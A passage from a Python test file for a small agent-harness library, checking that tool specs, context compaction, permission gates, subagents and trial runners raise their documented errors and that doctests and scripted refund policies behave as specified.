    def boom(order_id):
        raise KeyError(order_id)

    broken = ToolSpec(
        "order_status",
        "Look up.",
        {
            "type": "object",
            "properties": {"order_id": {"type": "string"}},
            "required": ["order_id"],
        },
        fn=boom,
    )

    def once(goal, steps):
        if not steps:
            return ("look", Action("order_status", {"order_id": "99999"}))
        return ("stop", Finish(steps[-1].observation))

    run = run_harness(
        "x", [broken], once, instructions="Go.", context_budget=500, token_budget=5000
    )
    assert run.trace.answer.startswith("Tool error: order_status failed. What failed:")


# ---- errors -----------------------------------------------------------------------------------


def test_every_documented_value_error_is_raised():
    seg = Segment("user", "hi")
    _raises(ValueError, lambda: Segment("narrator", "x"), "role must be one of")
    _raises(ValueError, lambda: Segment("user", "x", turn=-1), "turn must be an int >= 0")
    _raises(ValueError, lambda: Context([seg], budget=0), "budget must be an int > 0")
    _raises(ValueError, lambda: assemble({"a": [seg]}, ["a", "a"], 10), "repeated ['a']")
    _raises(ValueError, lambda: assemble({"a": [seg]}, ["b"], 10), "unknown ['b']")
    _raises(ValueError, lambda: clear_tool_results([seg], keep_last=-1), "keep_last must be")
    _raises(ValueError, lambda: compact([seg], keep_last_turns=1.5), "keep_last_turns must be")
    _raises(ValueError, lambda: MemoryStore().write("", "x"), "key must be a non-empty str")
    _raises(ValueError, lambda: HandoffNote(" "), "goal must be a non-empty str")
    turns = [Turn("hi", (ToolExchange("t", "", "r"),))]
    _raises(ValueError, lambda: simulate_session(turns, 100, "summarize"), "policy must be one of")
    _raises(ValueError, lambda: simulate_session(turns, -5, "none"), "budget must be an int > 0")
    _raises(ValueError, lambda: simulate_session(turns, 100, "clear", trigger=1.5), "trigger")
    _raises(ValueError, lambda: simulate_session([], 100, "none"), "turns is empty")
    _raises(ValueError, lambda: simulate_session(turns, 100, "none", facts={"f": ""}), "facts")
    _raises(ValueError, lambda: ToolSpec("bad name", "x"), "name must be an identifier")
    _raises(ValueError, lambda: ToolSpec("t", " "), "description of 't' must be")
    _raises(
        ValueError,
        lambda: ToolSpec("t", "x", {"properties": {}, "required": ["a"]}),
        "requires ['a']",
    )
    _raises(ValueError, lambda: ToolSpec("t", "x").as_tool(), "has no fn")
    _raises(ValueError, lambda: ToolCatalog([ToolSpec("t", "x"), ToolSpec("t", "y")]), "repeated")
    _raises(ValueError, lambda: sc.support_catalog().search("", k=1), "query must be")
    _raises(ValueError, lambda: sc.support_catalog().search("refund", k=0), "k must be an int")
    _raises(ValueError, lambda: paginate("abc", 0), "max_tokens must be an int >= 1")
    _raises(ValueError, lambda: paginate("abc", 5, page=2), "page must be between 1 and 1")
    _raises(ValueError, lambda: Rule("x", "maybe"), "decision must be one of")
    _raises(ValueError, lambda: Rule("", "allow"), "tool must be a non-empty pattern")
    _raises(ValueError, lambda: PermissionPolicy([], default="sometimes"), "default must be")
    _raises(ValueError, lambda: PermissionPolicy([], "allow", taint="allow"), "taint must be")
    _raises(
        ValueError, lambda: Gate([ToolSpec("t", "x")], PermissionPolicy([], "allow")), "has no fn"
    )
    _raises(
        ValueError,
        lambda: run_subagent("g", [], support_policy, instructions="i", max_return_tokens=0),
        "max_return_tokens",
    )
    _raises(
        ValueError,
        lambda: compare_isolation("g", [], parent_instructions="p", subagent_instructions="s"),
        "subtasks is empty",
    )
    _raises(ValueError, lambda: Task("T", "g", None, ("a",), ("a",)), "both requires and forbids")
    suite = sc.refund_suite()
    _raises(
        ValueError,
        lambda: run_trials(lambda r: support_policy, [], sc.RefundWorld, n_trials=1, seed=0),
        "suite is empty",
    )
    _raises(
        ValueError,
        lambda: run_trials(
            lambda r: support_policy, suite + suite[:1], sc.RefundWorld, n_trials=1, seed=0
        ),
        "unique",
    )
    _raises(
        ValueError,
        lambda: run_trials(lambda r: support_policy, suite, sc.RefundWorld, n_trials=0, seed=0),
        "n_trials must be",
    )
    _raises(ValueError, lambda: reliability_table([]), "counts is empty")
    _raises(ValueError, lambda: reliability_table([(3, 1)], k_max=4), "k_max must be")
    _raises(ValueError, lambda: sc.make_refund_policy(None, p_skip_check=2.0), "p_skip_check")
    _raises(ValueError, lambda: sc.turn_volatile(0), "t must be an int >= 1")
    tool = [ToolSpec("t", "x", fn=lambda: "r")]
    for kw, needle in (
        ({"context_budget": 0}, "context_budget"),
        ({"token_budget": -1}, "token_budget"),
        ({"max_steps": 0}, "max_steps"),
        ({"compact_at": 0}, "compact_at"),
        ({"compaction": "fold"}, "compaction must be one of"),
    ):
        params = dict(instructions="i", context_budget=100, token_budget=100)
        params.update(kw)
        _raises(ValueError, lambda p=params: run_harness("g", tool, support_policy, **p), needle)
    _raises(
        ValueError,
        lambda: run_harness(
            "g",
            [ToolSpec("t", "x")],
            support_policy,
            instructions="i",
            context_budget=9,
            token_budget=9,
        ),
        "with an fn",
    )
    for kw, needle in (
        ({"keep_last": -1}, "keep_last must be an int >= 0"),
        ({"compact_at": "0.5"}, "compact_at must be a number"),
        ({"loop_window": 1}, "loop_window must be an int >= 2"),
        ({"loop_window": 0}, "a smaller window can never see a repeat"),
        ({"max_obs_chars": -1}, "max_obs_chars must be an int >= 1"),
    ):
        params = dict(instructions="i", context_budget=100, token_budget=100)
        params.update(kw)
        _raises(ValueError, lambda p=params: run_harness("g", tool, support_policy, **p), needle)
    perm = PermissionPolicy([], "allow")
    _raises(
        ValueError,
        lambda: run_gated_agent("g", tool, support_policy, perm, loop_window=1),
        "loop_window must be an int >= 2",
    )
    _raises(
        ValueError,
        lambda: run_gated_agent("g", tool, support_policy, perm, max_obs_chars=0),
        "max_obs_chars",
    )
    _raises(
        ValueError,
        lambda: run_subagent("g", tool, support_policy, instructions="i", loop_window=1),
        "loop_window must be an int >= 2",
    )
    _raises(
        ValueError,
        lambda: run_subagent("g", tool, support_policy, instructions=" "),
        "instructions must be a non-empty str",
    )
    _raises(
        ValueError,
        lambda: run_subagent("g", tool, support_policy, instructions="i", max_return_tokens=6),
        "max_return_tokens must be None or an int > 6",
    )
    _raises(
        ValueError,
        lambda: compare_isolation(
            "g", ["not a subtask"], parent_instructions="p", subagent_instructions="s"
        ),
        "subtasks must hold Subtask",
    )
    _raises(ValueError, lambda: Task("", "g", None), "id must be a non-empty str")
    _raises(ValueError, lambda: Task("T", " ", None), "goal of task 'T' must be a non-empty str")
    _raises(
        ValueError,
        lambda: run_trials(lambda r: support_policy, suite, sc.RefundWorld, n_trials=1, seed=1.5),
        "seed must be an int",
    )
    _raises(
        ValueError,
        lambda: run_trials(lambda r: support_policy, suite, sc.RefundWorld, n_trials=1010, seed=0),
        "n_trials must be an int in 1..1009",
    )
    many = [Task(f"T{i}", "g", None) for i in range(trials_module.MAX_TASKS + 1)]
    _raises(
        ValueError,
        lambda: run_trials(lambda r: support_policy, many, sc.RefundWorld, n_trials=1, seed=0),
        "at most 991 keep the per-trial seeds distinct",
    )
    _raises(
        ValueError,
        lambda: run_trials(
            lambda r: support_policy, suite, sc.RefundWorld, n_trials=1, seed=0, max_steps=0
        ),
        "max_steps must be an int >= 1",
    )
    _raises(ValueError, lambda: trials_module._trial_seed(5, 0, 1009), "trial must be in 0..1008")
    _raises(
        ValueError, lambda: trials_module._trial_seed(5, 991, 0), "task_index must be in 0..990"
    )
    _raises(
        ValueError,
        lambda: simulate_session(turns, 100, "clear", keep_last_results=-1),
        "keep_last_results must be",
    )
    _raises(
        ValueError,
        lambda: simulate_session(turns, 100, "compact", keep_last_turns=-2),
        "keep_last_turns must be",
    )
    _raises(
        ValueError, lambda: PermissionPolicy([], "allow", write_default="maybe"), "write_default"
    )
    _raises(ValueError, lambda: paginate("abc", 5, page=0), "page must be an int >= 1")
    _raises(ValueError, lambda: sc.support_catalog().search("the and of"), "no keywords")
    _raises(ValueError, lambda: error_observation("t", ValueError(), suggestion=" "), "suggestion")
    first_turn = sc.support_session()[0]  # it calls order_history
    wrong = ToolCatalog([ToolSpec("ledger", "Order record shipping payment.")])
    _raises(ValueError, lambda: sc.turn_history(1, first_turn, wrong, set()), "did not find")
    _raises(ValueError, lambda: sc._order_id("no id here"), "goal names no five-digit order id")
    _raises(
        ValueError, lambda: sc.refundable_orders_policy("no customer", []), "goal names no customer"
    )
    _raises(ValueError, lambda: sc.research_policy("Acme Ltd terms", []), "goal names no known")


def test_every_documented_type_error_is_raised():
    seg = Segment("user", "x", turn=1)
    spec = ToolSpec("t", "x", fn=lambda: "r")
    perm = PermissionPolicy([], "allow")
    _raises(TypeError, lambda: Segment("user", 3), "text must be a str, got int: 3")
    _raises(TypeError, lambda: Segment("user", "x", name=3), "name must be a str, got int: 3")
    _raises(TypeError, lambda: mini_harness.step_segments("x", 1), "step must be a mini_agent Step")
    _raises(TypeError, lambda: compact([seg], 0, summarize="x"), "summarize must be callable")
    _raises(TypeError, lambda: compact([seg], 0, summarize=lambda s: 3), "must return a str")
    _raises(TypeError, lambda: MemoryStore().write("k", 3), "text must be a str, got int: 3")
    _raises(TypeError, lambda: HandoffNote("g", done="one item"), "not a single str")
    _raises(TypeError, lambda: paginate(3, 5), "text must be a str, got int: 3")
    _raises(TypeError, lambda: error_observation("t", "boom"), "error must be an exception")
    _raises(TypeError, lambda: error_observation("", ValueError()), "tool must be a non-empty str")
    _raises(
        TypeError, lambda: error_observation("t", ValueError(), ["a"]), "args must be a mapping"
    )
    _raises(TypeError, lambda: error_observation("t", ValueError(), suggestion=3), "suggestion")
    _raises(TypeError, lambda: ToolSpec("t", "x", schema=[]), "schema of 't' must be a mapping")
    _raises(
        TypeError,
        lambda: ToolSpec("t", "x", {"properties": []}),
        "schema['properties'] of 't' must be a mapping, got []",
    )
    _raises(
        TypeError,
        lambda: ToolSpec("t", "x", {"properties": {}, "required": "a"}),
        "schema['required'] of 't' must be a list of str",
    )
    _raises(TypeError, lambda: ToolSpec("t", "x", fn="run"), "fn of 't' must be callable")
    _raises(TypeError, lambda: ToolSpec("t", "x", writes=1), "writes of 't' must be a bool, got 1")
    _raises(TypeError, lambda: ToolCatalog(["t"]), "specs must hold ToolSpec")
    _raises(TypeError, lambda: Rule("t", "allow", when=3), "when must be callable")
    _raises(TypeError, lambda: Rule("t", "allow", reason=3), "reason must be a str, got int: 3")
    _raises(TypeError, lambda: PermissionPolicy(["allow"], "allow"), "rules must hold Rule")
    _raises(TypeError, lambda: perm.decide("t", {}), "spec must be a ToolSpec, got str: 't'")
    _raises(TypeError, lambda: perm.decide(spec, ["a"]), "args must be a mapping")
    _raises(TypeError, lambda: trifecta(["t"]), "tools must hold ToolSpec")
    _raises(TypeError, lambda: Gate([spec], "allow"), "policy must be a PermissionPolicy")
    _raises(TypeError, lambda: Gate([spec], perm, approver=3), "approver must be callable")
    _raises(TypeError, lambda: Gate([spec], perm, strict_rules=1), "strict_rules must be a bool")
    _raises(TypeError, lambda: Gate(["t"], perm), "tools must hold ToolSpec")
    _raises(TypeError, lambda: Task("T", "g", None, forbidden="x"), "not a single str")
    _raises(TypeError, lambda: Task("T", "g", None, required=["a", 2]), "required must hold str")
    _raises(TypeError, lambda: grade_outcome("T", None), "task must be a Task")
    _raises(TypeError, lambda: grade_trajectory("T", []), "task must be a Task")
    _raises(TypeError, lambda: disagreements([]), "report must be a TrialReport")
    params = dict(instructions="i", context_budget=100, token_budget=100)
    for kw, needle in (
        ({"permission": "allow"}, "permission must be a PermissionPolicy"),
        ({"summarize": "short"}, "summarize must be callable"),  # checked even under "clear"
        ({"approver": True}, "approver must be callable"),  # checked even with no policy
    ):
        _raises(
            TypeError,
            lambda kw=kw: run_harness("g", [spec], support_policy, **params, **kw),
            needle,
        )


def test_docstring_examples_hold():
    import importlib

    for name in MODULES:
        module = importlib.import_module(f"mini_harness.{name}")
        result = doctest.testmod(module)
        assert result.failed == 0, f"{result.failed} doctest failure(s) in mini_harness.{name}"
        assert result.attempted > 0, f"mini_harness.{name} has no docstring examples"


def test_scripted_policies_honour_the_step_contract():
    world = sc.RefundWorld()
    trace = run_agent(
        "Customer asks: please refund order 18342",
        [t.as_tool() for t in world.tools()],
        sc.make_refund_policy(__import__("random").Random(0)),
    )
    assert trace.status == "complete" and world.state() == frozenset({"18342"})
    view = sc._masked([Step("t", Action("order_status", {}), "Order 1: gift card (gift card)")])
    assert "gift card" not in view[0].observation


def _run_all() -> None:
    fns = [v for k, v in sorted(globals().items()) if k.startswith("test_") and callable(v)]
    for fn in fns:
        fn()
        print(f"  ok  {fn.__name__}")
    print(f"\n{len(fns)} tests passed.")


if __name__ == "__main__":
    _run_all()
